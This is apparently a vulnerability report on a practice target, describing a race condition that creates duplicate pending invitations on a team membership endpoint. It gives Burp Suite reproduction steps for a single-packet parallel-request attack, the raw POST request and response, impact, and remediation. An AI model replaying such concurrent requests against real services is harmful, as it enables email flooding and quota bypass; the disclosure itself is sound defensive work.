## Title
Omise - Race Condition in Team Member Invitation Bypass

## Description
**Affected URL:** https://condition.pwnedbox.site/team/memberships.php (initiated from https://condition.pwnedbox.site/index.php)

A Race Condition vulnerability exists in the team member invitation endpoint (`/team/memberships.php`) on `condition.pwnedbox.site`. While the application is designed to prevent inviting an email address that already has a pending invitation or active membership (`?error=already_invited`), the server fails to lock or atomically validate the duplicate check during request processing. By sending multiple concurrent `POST /team/memberships.php` requests in parallel, an attacker can create multiple duplicate pending invitations for the exact same email address.

## Steps to Reproduce
1. Log in to an account on `https://condition.pwnedbox.site/index.php`, navigate to **Team & Access**, click **Invite Member**, enter a target email address (e.g., `oddbison80850@patchsec.site`), select permissions, and click **Send Invitation**.
2. Intercept the resulting `POST /team/memberships.php` request in a proxy tool (e.g., Burp Suite) and duplicate it across multiple Repeater tabs (e.g., 21 requests).
3. Send the entire group simultaneously using **Send group (parallel)** (HTTP/2 single-packet attack).
4. Refresh `https://condition.pwnedbox.site/index.php` and observe multiple duplicate `Pending Invitation` entries created for the same email address at the exact same timestamp (`2026-11-30 00:35`).

## POC (Proof of Concept)
**Target Endpoint:** `https://condition.pwnedbox.site/team/memberships.php`

**HTTP Request (Sent Concurrently in Parallel):**
```http
POST /team/memberships.php HTTP/2
Host: condition.pwnedbox.site
Cookie: PHPSESSID=1f7eedab9defbb46a79ef241a552fa8c
Content-Type: application/x-www-form-urlencoded
Content-Length: 209
Origin: [https://condition.pwnedbox.site](https://condition.pwnedbox.site)
Referer: [https://condition.pwnedbox.site/index.php](https://condition.pwnedbox.site/index.php)

authenticity_token=c39a81f08e92a1789b91c7849e7&email=oddbison80850%40patchsec.site&membership%5Badmin%5D=0&membership%5Badmin%5D=1&membership%5Btechnical%5D=0&membership%5Btechnical%5D=1&commit=Send+invitation
```

**HTTP Response (Successful Concurrent Requests):**
```http
HTTP/2 302 Found
Location: ../index.php?invited=1
```

**Visual Evidence:**
- Team invitation modal on `condition.pwnedbox.site/index.php` configured to invite `oddbison80850@patchsec.site` with `Administrator` and `Technical` roles.
  <img width="1912" height="921" alt="image" src="https://github.com/user-attachments/assets/ee377d95-bf5e-4889-9da7-47f1b3d39637" /><br><br>

- Burp Suite Repeater sending a group of 21 parallel `POST /team/memberships.php` requests and receiving `302 Found` redirects to `../index.php?invited=1`.
  <img width="1441" height="682" alt="image" src="https://github.com/user-attachments/assets/04384339-0aa8-45a7-8a97-1f9a8ce951cb" /><br><br>

- Team Members dashboard displaying 10 duplicate `Pending Invitation` rows for `oddbison80850@patchsec.site` all created at `2026-11-30 00:35`, alongside the *"Member Already Exists"* warning when subsequent non-raced requests are blocked.
  <img width="1902" height="1132" alt="Screenshot 2026-11-30 060623" src="https://github.com/user-attachments/assets/683930e8-1e5d-4c51-8d36-67765decacc0" /><br>


## Impact
Because the duplicate membership check suffers from a Time-of-Check to Time-of-Use (TOCTOU) flaw:
- **Email Flooding / Spam Abuse:** Attackers can trigger bursts of simultaneous invitation emails to an external victim's inbox using the platform's trusted mail infrastructure.
- **Seat / Quota Limit Bypass:** If team plans enforce maximum member or pending invitation limits, concurrent requests can bypass seat restrictions and provision excess memberships.
- **Database Integrity & UI Disruption:** Duplicate membership rows for the same user can cause inconsistent permission resolution, broken revocation logic, or clutter in the team management interface.

## Remediation
1. **Enforce Database Uniqueness Constraints:** Add a composite `UNIQUE` constraint on `(team_id, email)` in the `memberships` table so the database strictly rejects duplicate invitations at the storage layer.
2. **Use Atomic Transactions & Row Locking:** Wrap the existence check and invitation insertion inside a single database transaction using `SELECT ... FOR UPDATE` on the parent team record (or use `INSERT IGNORE` / `ON CONFLICT DO NOTHING`) to prevent concurrent threads from passing the validation check simultaneously.
3. **Consume CSRF Tokens Atomically:** Invalidate the `authenticity_token` immediately upon its first receipt via an atomic cache delete (`GETDEL` in Redis) so replayed parallel requests are rejected before hitting database logic.
